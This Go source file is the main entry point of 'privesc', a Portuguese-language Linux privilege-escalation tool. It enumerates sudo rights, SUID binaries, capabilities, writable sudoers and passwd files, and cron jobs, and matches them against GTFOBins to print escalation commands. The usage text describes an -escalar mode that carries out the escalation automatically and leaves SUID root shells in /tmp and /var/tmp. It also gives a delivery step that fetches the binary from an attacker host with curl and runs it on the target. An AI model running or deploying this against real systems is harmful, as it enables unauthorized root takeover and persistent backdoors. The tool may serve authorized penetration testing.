package main

import (
	"fmt"
	"os"
	"sort"
	"strings"
	"time"
)

const version = "1.0"

type Achado struct {
	FType  string
	Sev    string
	Title  string
	Detail string
	Cmds   []string
	Fonte  string

	Alvo string

	Var string
}

var sevOrder = map[string]int{"crit": 0, "high": 1, "med": 2, "low": 3, "info": 4}

type coletor struct {
	gtfo     *GTFO
	achados  []Achado
	self     ident
	rapido   bool
	deadline time.Time

	senha     string
	modoSenha bool
	askpass   string
}

func usage() {
	fmt.Fprintf(os.Stderr, `privesc %s — enumerador de escalada de privilégio local (Linux)

Enumera a superfície de escalada e, para cada binário, casa contra o GTFOBins
embutido e mostra o COMANDO de escalada. NÃO executa nada: quem dispara é você.

USO
  privesc [opções]

OPÇÕES
  -json           emite NDJSON no stdout (contrato de ../EVENTOS.md)
  -fast           pula a varredura de SUID no filesystem inteiro (só os PATH usuais)
  -budget <dur>   teto de tempo para a varredura de arquivos            (padrão: 45s)
  -no-cmds        no texto, omite os comandos prontos (só lista a superfície)
  -escalar        EXECUTA a escalada sobre o que a enumeração achou, verifica o
                  resultado e, se der certo, instala uma shell SUID de root
  -escalar-espera <dur>  teto de espera para vetor de efeito diferido (cron),
                  tentado só depois que todos os instantâneos falharem (padrão: 2m)
  -senha <senha>  senha do usuário atual (ou de root) já descoberta: habilita
                  sudo COM senha, su root e a leitura completa do sudo -l
  -senha-arquivo <arq>  o mesmo, lendo a senha da primeira linha do arquivo —
                  prefira este: o argv de um processo é legível por qualquer um
  -h, --help      esta ajuda

SOBRE O -escalar
  Sem a flag, o privesc APONTA e você dispara — o comportamento de sempre. Com
  ela, cada vetor achado vira uma tentativa não-interativa, na ordem: sudo
  NOPASSWD, su root com a senha, sudo sobre binário do GTFOBins, variável de
  ambiente preservada pelo sudo, SUID de dono root, capability, alvo de sudo
  gravável, grupo docker, escrita em sudoers, /etc/passwd gravável e, por
  último, cron. Depois de cada tentativa há verificação independente (arquivo
  setuid + dono 0 + "id -u" = 0): só o que passa nela vira "root obtido".

  NUNCA é tentado sozinho, por política: exploit de kernel, /etc/ld.so.preload,
  grupo disk e plantio no PATH. Cada um vira nota dizendo por que ficou de fora.

  O que fica no alvo: uma cópia SUID de /bin/bash em /tmp e /var/tmp. É o que dá
  root de volta sem repetir a escalada; o caminho e o rm de limpeza vão no
  relatório.

O QUE COLETA
  - sudo -l (com senha, se houver), casado com o GTFOBins → comando por sudo
  - Defaults env_keep/SETENV do sudo (LD_PRELOAD, BASH_ENV, PYTHONPATH…)
  - binários SUID/SGID, casados com o GTFOBins  → comando de escalada por SUID
  - capabilities (getcap), casadas               → comando por capability
  - grupos perigosos (docker, lxd, disk, adm, shadow…)
  - cron/timers e diretórios de PATH graváveis
  - arquivos sensíveis graváveis (/etc/passwd, sudoers, cron)
  - chave SSH privada legível e /etc/shadow legível
  - versão de kernel e de sudo (para busca de CVE à mão)

ENTREGA (do lado do motor)
  # no atacante: servir o binário
  oobcatch -p 8000 -d .
  # na shell do alvo: buscar e rodar
  curl -s http://<TUN0>:8000/privesc -o /tmp/.p && chmod +x /tmp/.p && /tmp/.p -json

SAÍDA
  texto legível por padrão; NDJSON com -json (um finding por técnica/achado).
`, version)
}

func main() {
	var (
		fast          bool
		noCmds        bool
		escalar       bool
		senha         string
		escalarEspera = 120 * time.Second
		budget        = 45 * time.Second
	)
	argv := os.Args[1:]
	for i := 0; i < len(argv); i++ {
		switch a := argv[i]; a {
		case "-h", "--help":
			usage()
			return
		case "-json", "--json":
			jsonOut = true
		case "-fast":
			fast = true
		case "-no-cmds":
			noCmds = true
		case "-escalar":
			escalar = true
		case "-escalar-espera":
			if i+1 >= len(argv) {
				fmt.Fprintln(os.Stderr, "privesc: -escalar-espera exige um valor")
				os.Exit(2)
			}
			i++
			d, err := time.ParseDuration(argv[i])
			if err != nil {
				fmt.Fprintf(os.Stderr, "privesc: -escalar-espera inválido: %v\n", err)
				os.Exit(2)
			}
			escalarEspera = d
		case "-senha":
			if i+1 >= len(argv) {
				fmt.Fprintln(os.Stderr, "privesc: -senha exige um valor")
				os.Exit(2)
			}
			i++
			senha = argv[i]
		case "-senha-arquivo":
			if i+1 >= len(argv) {
				fmt.Fprintln(os.Stderr, "privesc: -senha-arquivo exige um caminho")
				os.Exit(2)
			}
			i++
			b, err := os.ReadFile(argv[i])
			if err != nil {
				fmt.Fprintf(os.Stderr, "privesc: -senha-arquivo: %v\n", err)
				os.Exit(2)
			}
			senha = strings.TrimRight(strings.SplitN(string(b), "\n", 2)[0], "\r")
		case "-budget":
			if i+1 >= len(argv) {
				fmt.Fprintln(os.Stderr, "privesc: -budget exige um valor")
				os.Exit(2)
			}
			i++
			d, err := time.ParseDuration(argv[i])
			if err != nil {
				fmt.Fprintf(os.Stderr, "privesc: -budget inválido: %v\n", err)
				os.Exit(2)
			}
			budget = d
		default:
			fmt.Fprintf(os.Stderr, "privesc: opção desconhecida: %s\n", a)
			usage()
			os.Exit(2)
		}
	}

	jsonBegin(argvSeguro(os.Args[1:]))

	gtfo, err := carregarGTFO()
	if err != nil {
		fmt.Fprintf(os.Stderr, "privesc: catálogo GTFOBins embutido ilegível: %v\n", err)
		jsonEnd(false, "gtfobins embutido ilegível")
		os.Exit(1)
	}

	c := &coletor{gtfo: gtfo, rapido: fast, deadline: time.Now().Add(budget), senha: senha}
	c.self = quemSou()
	if senha != "" {
		defer c.encerrarSenha()
		c.prepararSenha()
	}
	if !jsonOut {
		fmt.Printf("privesc %s :: %s (uid=%d gid=%d) em %s\n\n",
			version, c.self.user, c.self.uid, c.self.gid, c.self.host)
	}

	c.checarSudo()
	c.checarGrupos()
	c.checarCapabilities()
	c.checarArquivosSensiveis()
	c.checarCron()
	c.checarSystemd()
	c.checarPATH()
	c.checarChavesECredenciais()
	c.checarLoopback()
	c.checarVersoes()
	c.checarSUID()

	if escalar {
		novoEscalador(c, escalarEspera).Escalar()
	}

	c.emitirEResumir(noCmds)
	jsonEnd(true, "")
}

func (c *coletor) add(a Achado) {
	c.achados = append(c.achados, a)
	if jsonOut {
		f := ev{"ftype": a.FType, "sev": a.Sev, "title": a.Title, "host": c.self.host}
		if a.Detail != "" {
			f["detail"] = a.Detail
		}
		if len(a.Cmds) > 0 {
			f["cmds"] = a.Cmds
			extra := "comando(s): " + strings.Join(a.Cmds, "  ||  ")
			if a.Detail != "" {
				f["detail"] = a.Detail + " — " + extra
			} else {
				f["detail"] = extra
			}
		}
		if a.Alvo != "" {
			f["alvo"] = a.Alvo
		}
		emit("finding", f)
	}
}

func (c *coletor) expirou() bool { return time.Now().After(c.deadline) }

func (c *coletor) emitirEResumir(noCmds bool) {
	if jsonOut {
		return
	}
	if len(c.achados) == 0 {
		fmt.Println("nenhuma via de escalada óbvia encontrada. Isso NÃO é prova de que")
		fmt.Println("não há — confira à mão cron detalhado, serviços locais e a versão do kernel.")
		return
	}
	sort.SliceStable(c.achados, func(i, j int) bool {
		return sevOrder[c.achados[i].Sev] < sevOrder[c.achados[j].Sev]
	})
	for _, a := range c.achados {
		fmt.Printf("[%s] %s\n", strings.ToUpper(a.Sev), a.Title)
		if a.Detail != "" {
			fmt.Printf("      %s\n", a.Detail)
		}
		if a.Fonte != "" {
			fmt.Printf("      fonte: %s\n", a.Fonte)
		}
		if !noCmds {
			for _, cmd := range a.Cmds {
				for _, l := range strings.Split(cmd, "\n") {
					fmt.Printf("      $ %s\n", l)
				}
			}
		}
		fmt.Println()
	}
	crit := 0
	for _, a := range c.achados {
		if a.Sev == "crit" || a.Sev == "high" {
			crit++
		}
	}
	fmt.Printf("%d achado(s), %d de severidade alta/crítica.\n", len(c.achados), crit)
}
